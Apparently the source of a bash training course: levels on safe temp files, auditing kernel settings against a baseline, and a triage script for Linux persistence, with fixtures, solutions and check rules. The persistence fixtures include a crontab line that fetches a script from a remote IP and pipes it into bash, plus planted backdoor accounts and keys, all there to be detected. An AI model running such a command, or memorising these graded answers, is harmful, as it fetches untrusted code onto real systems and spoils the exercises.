Predictable temp names (CWE-377) have given local attackers root more than once, through symlink tricks against scripts run by root. `mktemp` creates the file atomically with a random name and private permissions; `trap ... EXIT` makes sure it is gone afterwards.

## check

- case main: The sample log
- case other: Another night
- require /mktemp/: Create the working file with mktemp.
- require /trap\s/: Clean up with trap ... EXIT.
- forbid /\/tmp\/report/: Do not use the fixed name /tmp/report.txt.

@@@ level sh-69
title: Against the baseline
act: 7
concepts: comparing settings, associative arrays, reports
read: bash-arrays, bash-loops

## brief

`baseline.txt` says how a server's kernel settings should be. `current.txt` says how they are. Both use `name = value`, with any amount of space round the `=`, and may have `#` comments and blank lines. If a setting appears twice in `current.txt`, the **last** one counts.

For each setting in the baseline, in its order, print one of:

```text
PASS net.ipv4.ip_forward
FAIL kernel.randomize_va_space is 0, should be 2
MISSING kernel.kptr_restrict, should be 1
```

Finish with `1 of 3 correct`. Exit with status 1 if anything is wrong.

## files

```file baseline.txt
# agreed in January
net.ipv4.ip_forward = 0
kernel.randomize_va_space = 2

kernel.kptr_restrict = 1
```

```file current.txt
kernel.randomize_va_space=0
net.ipv4.ip_forward   =   0
vm.swappiness = 60
```

```file current.txt case=good
net.ipv4.ip_forward = 1
kernel.kptr_restrict=1
# net.ipv4.ip_forward = 1
kernel.randomize_va_space = 2
net.ipv4.ip_forward = 0
```

## starter

```bash starter
#!/bin/bash
declare -A CURRENT

while IFS='=' read -r NAME VALUE; do
  CURRENT[$NAME]=$VALUE
done < current.txt
```

## solution

```bash solution
#!/bin/bash
declare -A CURRENT

clean() {
  sed 's/#.*//; s/[[:space:]]//g; /^$/d' "$1"
}

while IFS='=' read -r NAME VALUE; do
  CURRENT[$NAME]=$VALUE
done < <(clean current.txt)

GOOD=0
TOTAL=0
while IFS='=' read -r NAME WANT; do
  TOTAL=$((TOTAL + 1))
  HAVE=${CURRENT[$NAME]}
  if [[ -z $HAVE ]]; then
    echo "MISSING $NAME, should be $WANT"
  elif [[ $HAVE == "$WANT" ]]; then
    echo "PASS $NAME"
    GOOD=$((GOOD + 1))
  else
    echo "FAIL $NAME is $HAVE, should be $WANT"
  fi
done < <(clean baseline.txt)

echo "$GOOD of $TOTAL correct"
[[ $GOOD -eq $TOTAL ]]
```

## hints

- Clean both files the same way first. `sed` can drop comments, spaces and blank lines in one go.
- `done < <(clean current.txt)` reads from a command, and keeps your variables. A pipe into `while` would lose them.
- Storing a setting twice keeps the last one, which is the rule you want.
- The status of the last command is the status of the script.

## debrief

This is what configuration scanners do, with a longer list. Run it every night, and you find out about a weakened server before somebody else does.

## check

- case main: One of each
- case good: Set twice, and set in a comment
- exit main 1

@@@ level sh-20
title: Persistence hunt
act: 7
difficulty: boss
concepts: everything so far
read: linux-persistence, bash-find, bash-awk

## brief

The compromised server's disk is mounted at `image/`, and `exe.txt` holds `ls -l /proc/*/exe` from the live box. Write a triage script that reports five kinds of persistence, each under a heading, in this order:

1. `[accounts]`: users other than root with UID 0, as `NAME has UID 0`
2. `[ssh keys]`: lines in `image/home/*/.ssh/authorized_keys` and `image/root/.ssh/authorized_keys` whose key comment (the last word) does not end in `@kestrel.example`, as `FILE: COMMENT`
3. `[cron]`: lines in `image/etc/crontab` that pipe `curl` or `wget` into `sh` or `bash`, printed as they are
4. `[services]`: files in `image/etc/systemd/system/*.service` whose `ExecStart=` path starts with `/tmp/`, `/var/tmp/` or `/dev/shm/`, as `NAME.service runs PATH`
5. `[processes]`: lines of `exe.txt` ending in `(deleted)`, as `PID runs a deleted binary: PATH`

End with `N findings`. Headings always print, even when empty. Files are checked in glob (sorted) order.

## files

```file image/etc/passwd
root:x:0:0:root:/root:/bin/bash
deploy:x:1001:1001::/home/deploy:/bin/bash
sysupdate:x:0:0::/root:/bin/bash
ana:x:1002:1002::/home/ana:/bin/zsh
```

```file image/root/.ssh/authorized_keys
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl admin@kestrel.example
```

```file image/home/deploy/.ssh/authorized_keys
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGq2fYqUeAA6M4i5Bq8m9Zq4D8XyGQ3zjRk6c1o0bC7a deploy@kestrel.example
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7k9lR2n2xvW8bT3p0bKq root@kali
```

```file image/home/ana/.ssh/authorized_keys
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIB7V2xTq0lHk3cJm5g9n1wPz4rS8uYvA6dE0fG2hI3jK ana@kestrel.example
```

```file image/etc/crontab
17 * * * * root cd / && run-parts --report /etc/cron.hourly
*/5 * * * * root curl -fsSL http://203.0.113.77/u.sh | bash
```

```file image/etc/systemd/system/nginx.service
[Unit]
Description=nginx
[Service]
ExecStart=/usr/sbin/nginx -g 'daemon off;'
```

```file image/etc/systemd/system/dbus-helper.service
[Unit]
Description=D-Bus helper
[Service]
ExecStart=/dev/shm/.dbus-helper --quiet
Restart=always
```

```file exe.txt
lrwxrwxrwx 1 root root 0 Mar 14 02:50 /proc/1/exe -> /usr/lib/systemd/systemd
lrwxrwxrwx 1 www-data www-data 0 Mar 14 02:50 /proc/901/exe -> /usr/sbin/nginx
lrwxrwxrwx 1 root root 0 Mar 14 02:50 /proc/3310/exe -> /tmp/.x (deleted)
```

```file image/etc/passwd case=clean
root:x:0:0:root:/root:/bin/bash
ana:x:1002:1002::/home/ana:/bin/zsh
```

```file image/home/deploy/.ssh/authorized_keys case=clean
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGq2fYqUeAA6M4i5Bq8m9Zq4D8XyGQ3zjRk6c1o0bC7a deploy@kestrel.example
```

```file image/etc/crontab case=clean
17 * * * * root cd / && run-parts --report /etc/cron.hourly
```

```file exe.txt case=clean
lrwxrwxrwx 1 root root 0 Mar 15 08:00 /proc/1/exe -> /usr/lib/systemd/systemd
```

```remove image/etc/systemd/system/dbus-helper.service case=clean
```

## starter

```bash starter
#!/bin/bash
findings=0

echo "[accounts]"
# ...

echo "$findings findings"
```

## solution

```bash solution
#!/bin/bash
findings=0

echo "[accounts]"
while IFS=: read -r name _ uid _; do
  if [ "$uid" -eq 0 ] && [ "$name" != "root" ]; then
    echo "$name has UID 0"
    findings=$((findings + 1))
  fi
done < image/etc/passwd

echo "[ssh keys]"
for file in image/home/*/.ssh/authorized_keys image/root/.ssh/authorized_keys; do
  [ -f "$file" ] || continue
  while read -r line; do
    [ -z "$line" ] && continue
    comment=${line##* }
    if [[ $comment != *@kestrel.example ]]; then
      echo "$file: $comment"
      findings=$((findings + 1))
    fi
  done < "$file"
done

echo "[cron]"
while IFS= read -r line; do
  if [[ $line =~ (curl|wget).*\|[[:space:]]*(ba)?sh ]]; then
    echo "$line"
    findings=$((findings + 1))
  fi
done < image/etc/crontab

echo "[services]"
for unit in image/etc/systemd/system/*.service; do
  [ -f "$unit" ] || continue
  path=$(grep -E '^ExecStart=' "$unit" | head -1 | sed -E 's/^ExecStart=([^ ]+).*/\1/')
  case "$path" in
    /tmp/*|/var/tmp/*|/dev/shm/*)
      echo "${unit##*/} runs $path"
      findings=$((findings + 1))
      ;;
  esac
done

echo "[processes]"
while read -r line; do
  if [[ $line == *"(deleted)" ]]; then
    pid=$(echo "$line" | sed -E 's|.*/proc/([0-9]+)/exe.*|\1|')
    target=$(echo "$line" | sed -E 's/.* -> (.*) \(deleted\)$/\1/')
    echo "$pid runs a deleted binary: $target"
    findings=$((findings + 1))
  fi
done < exe.txt

echo "$findings findings"
```

## hints

- Build it one section at a time and press **Run** after each.
- `${line##* }` keeps everything after the last space: the key comment.
- `[[ $comment != *@kestrel.example ]]` is a pattern test, true when the comment does not end with the company domain.
- `${unit##*/}` strips the folder from a path; `sed -E 's/^ExecStart=([^ ]+).*/\1/'` keeps the program path.
- Increase `findings` in every section and print it last.

## debrief

Each of these is a real, common Linux persistence technique (MITRE ATT&CK T1136 accounts, T1098.004 SSH keys, T1053.003 cron, T1543.002 systemd services), and a binary that deleted itself after starting is a strong sign of malware. Tools such as osquery, Velociraptor and chkrootkit automate these checks; knowing how to do them by hand is what lets you trust (and extend) their results.

## check

- case main: The compromised server
- case clean: A clean server
